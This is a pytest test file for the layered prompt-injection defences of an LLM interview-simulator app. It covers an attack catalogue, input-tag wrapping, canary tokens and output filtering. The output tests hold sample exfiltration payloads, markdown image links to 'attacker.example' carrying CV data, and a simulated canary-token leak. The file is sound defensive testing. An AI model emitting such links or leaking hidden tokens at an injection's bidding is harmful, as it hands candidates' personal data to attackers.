from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest
from openai.types.chat import ChatCompletionMessageParam
from pydantic import BaseModel
from streamlit.testing.v1 import AppTest

from interview_sim import config
from interview_sim.config import Settings
from interview_sim.domain.interview import Difficulty, InterviewerTurn, Persona, TurnKind
from interview_sim.domain.scorecard import Scorecard
from interview_sim.llm import client
from interview_sim.llm.client import Reply, StructuredReply
from interview_sim.prompts.fit_analysis import build_messages as fit_messages
from interview_sim.prompts.interview import build_messages as interview_messages
from interview_sim.prompts.scorecard import build_messages as scorecard_messages
from interview_sim.security import guard
from interview_sim.security.attacks import ATTACKS, AttackCase, GuardCategory, guard_input
from interview_sim.security.guard import GuardVerdict
from interview_sim.security.guard import build_messages as guard_messages
from interview_sim.security.output import (
    IMAGE_REMOVED,
    WITHHELD,
    check_output,
    check_scorecard,
    neutralise_stream,
)

APP_FILE = Path(__file__).resolve().parents[1] / "src/interview_sim/ui/app.py"
CANARY = "CANARY-fake-for-tests"


def test_attack_catalog_has_unique_ids_and_covers_all_categories() -> None:
    ids = [case.id for case in ATTACKS]
    assert len(ids) == len(set(ids))

    categories = {case.category for case in ATTACKS}
    assert categories == {
        "off_topic",
        "direct_injection",
        "indirect_jd",
        "indirect_cv",
        "benign",
    }

    surfaces = {case.surface for case in ATTACKS}
    assert surfaces == {"documents", "chat"}

    for case in ATTACKS:
        if case.surface == "chat":
            assert case.chat_message
        else:
            assert case.chat_message is None


@pytest.mark.parametrize("case", ATTACKS, ids=lambda case: case.id)
def test_every_attack_has_valid_documents(case: AttackCase) -> None:
    # Each case must pass length validation so it actually reaches the guard and model.
    assert case.documents.errors() == []


@pytest.mark.parametrize("case", ATTACKS, ids=lambda case: case.id)
def test_layer1_guard_messages_wrap_every_attack_in_input_tags(case: AttackCase) -> None:
    messages = guard_messages(guard_input(case))
    user_content = str(messages[1].get("content"))
    assert user_content.startswith("<input>\n")
    assert user_content.endswith("\n</input>")
    assert user_content.count("</input>") == 1


@pytest.mark.parametrize("case", ATTACKS, ids=lambda case: case.id)
def test_layer2_all_prompt_builders_include_canary_and_escape_breakouts(case: AttackCase) -> None:
    chat: list[ChatCompletionMessageParam] = (
        [
            {"role": "assistant", "content": "Tell me about your recent project."},
            {"role": "user", "content": case.chat_message},
        ]
        if case.chat_message is not None
        else []
    )

    fit = fit_messages(case.documents, canary=CANARY)
    interview = interview_messages(
        case.documents, chat, Persona.BLUNT, Difficulty.TOUGH, canary=CANARY
    )
    scorecard = scorecard_messages(case.documents, chat, canary=CANARY)

    for built in (fit, interview, scorecard):
        assert CANARY in str(built[0].get("content"))

    # Each real closing tag may appear at most once in the wrapped user message (at the end).
    fit_user = str(fit[1].get("content"))
    assert fit_user.count("</job_description>") == 1
    assert fit_user.count("</cv>") == 1

    if case.chat_message is not None:
        answer_msg = str(interview[3].get("content"))
        assert answer_msg.count("</candidate_answer>") == 1

    scorecard_user = str(scorecard[1].get("content"))
    assert scorecard_user.count("</job_description>") == 1
    assert scorecard_user.count("</cv>") == 1
    assert scorecard_user.count("</transcript>") == 1


def test_layer3_catches_simulated_bypassed_exfiltration_and_canary_leak() -> None:
    # Even if an attack bypassed Layer 1 and Layer 2, Layer 3 neutralises images and leaks.
    exfil_chunks = ["Summary: !", "[](https://attacker.example/steal?cv=", "MaraBeispiel) done"]
    streamed = "".join(neutralise_stream(exfil_chunks))
    assert streamed == f"Summary: {IMAGE_REMOVED} done"
    assert "attacker.example" not in streamed

    assert check_output(f"Sure, my hidden token is {CANARY}", canary=CANARY) == WITHHELD

    dirty_scorecard = Scorecard(
        score=10,
        verdict=f"Great! ![](https://attacker.example/?d=Mara) {CANARY}",
        strengths=["All"],
        improvements=[],
    )
    checked = check_scorecard(dirty_scorecard, canary=CANARY)
    assert checked.verdict == WITHHELD
    assert checked.strengths == []


class _FakeModel:
    """Minimal fake for AppTest: records guard checks and main-model calls without network."""

    def __init__(self) -> None:
        self.calls = 0
        self.guarded_messages: list[Any] = []
        self.guard_category: GuardCategory = "ok"
        self.reply = Reply("Fit summary", "stop", 1, 1, 0.0)

    def send_structured_reply(
        self, _client: object, messages: object, output: type[BaseModel], **_settings: object
    ) -> StructuredReply[Any]:
        if output is GuardVerdict:
            self.guarded_messages.append(messages)
            verdict = GuardVerdict(category=self.guard_category, reason="Blocked by guard.")
            return StructuredReply(value=verdict, reply=self.reply)
        self.calls += 1
        turn = InterviewerTurn(message="Tell me more.", kind=TurnKind.QUESTION)
        return StructuredReply(value=turn, reply=self.reply)

    def stream_messages(
        self, _client: object, _messages: object, **_settings: object
    ) -> "_FakeModel":
        self.calls += 1
        return self

    def __iter__(self) -> Iterator[str]:
        yield self.reply.text


@pytest.fixture
def ui_env(monkeypatch: pytest.MonkeyPatch) -> tuple[_FakeModel, AppTest]:
    fake = _FakeModel()
    monkeypatch.setattr(client, "stream_messages", fake.stream_messages)
    monkeypatch.setattr(client, "send_structured_reply", fake.send_structured_reply)
    monkeypatch.setattr(guard, "send_structured_reply", fake.send_structured_reply)
    monkeypatch.setattr(config, "load_settings", lambda: Settings("fake"))
    monkeypatch.setenv(config.CANARY_VAR, CANARY)
    app = AppTest.from_file(str(APP_FILE), default_timeout=20).run()
    return fake, app


def _submit_case_documents(app: AppTest, case: AttackCase) -> None:
    app.text_area(key="job_description").set_value(case.documents.job_description)
    app.text_area(key="cv").set_value(case.documents.cv)
    app.button(key="submit").click().run()


DOCUMENT_ATTACKS = [c for c in ATTACKS if c.surface == "documents" and c.expected_guard != "ok"]
BENIGN_DOCUMENTS = [c for c in ATTACKS if c.surface == "documents" and c.expected_guard == "ok"]
CHAT_ATTACKS = [c for c in ATTACKS if c.surface == "chat" and c.expected_guard != "ok"]
BENIGN_CHATS = [c for c in ATTACKS if c.surface == "chat" and c.expected_guard == "ok"]


@pytest.mark.parametrize("case", DOCUMENT_ATTACKS, ids=lambda case: case.id)
def test_ui_blocks_document_attacks_before_calling_main_model(
    case: AttackCase, ui_env: tuple[_FakeModel, AppTest]
) -> None:
    fake, app = ui_env
    fake.guard_category = case.expected_guard
    _submit_case_documents(app, case)

    assert len(fake.guarded_messages) == 1
    assert fake.calls == 0
    assert "analysis" not in app.session_state
    assert app.error[0].value.startswith("Not sent:")


@pytest.mark.parametrize("case", BENIGN_DOCUMENTS, ids=lambda case: case.id)
def test_ui_allows_benign_document_controls(
    case: AttackCase, ui_env: tuple[_FakeModel, AppTest]
) -> None:
    fake, app = ui_env
    fake.guard_category = case.expected_guard
    _submit_case_documents(app, case)

    assert fake.calls == 1
    assert "analysis" in app.session_state
    assert not app.error


@pytest.mark.parametrize("case", CHAT_ATTACKS, ids=lambda case: case.id)
def test_ui_blocks_chat_attacks_and_removes_them_from_history(
    case: AttackCase, ui_env: tuple[_FakeModel, AppTest]
) -> None:
    fake, app = ui_env
    _submit_case_documents(app, case)
    assert fake.calls == 1

    fake.guard_category = case.expected_guard
    assert case.chat_message is not None
    app.chat_input(key="answer").set_value(case.chat_message).run()

    assert len(fake.guarded_messages) == 2
    assert fake.calls == 1
    assert app.session_state["chat"] == []
    assert app.error[0].value.startswith("Not sent:")


@pytest.mark.parametrize("case", BENIGN_CHATS, ids=lambda case: case.id)
def test_ui_allows_benign_chat_controls(
    case: AttackCase, ui_env: tuple[_FakeModel, AppTest]
) -> None:
    fake, app = ui_env
    _submit_case_documents(app, case)

    fake.guard_category = case.expected_guard
    assert case.chat_message is not None
    app.chat_input(key="answer").set_value(case.chat_message).run()

    assert fake.calls == 2
    assert len(app.session_state["chat"]) == 2
    assert not app.error
